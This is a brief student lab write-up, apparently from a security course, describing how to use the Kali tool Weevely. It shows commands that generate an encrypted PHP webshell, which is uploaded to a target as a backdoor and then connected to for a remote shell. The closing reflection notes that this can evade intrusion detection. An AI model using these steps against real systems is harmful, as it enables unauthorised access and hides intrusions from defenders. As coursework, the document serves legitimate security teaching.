# Weevely
Weevely is a Kali tool that creates an encrypted webshell agent for you with a password that you choose, which you can then upload as a php file to a target to create a backdoor. It essentially simplifies the process of last week's webshell assignment as it does the script writing and reverse shelling part for you, all the while encrypting the information being sent back and forth so it is only visible to the person using it. 

To generate an agent, run the following command:
```bash
weevely generate [password] [filename]
```

Then copy the agent to the target, and run the following command:

```bash
weevely http://[target ip]/[path to weevely file] [password]
```

And now you have a reverse shell that is encrypted to the target computer.

## Reflection
This assignment was fairly straightforward, as it essentially simplifies the previous work we have done with other webshells. This also obfuscates the process, possibly fooling IDS's about our presence through encryption.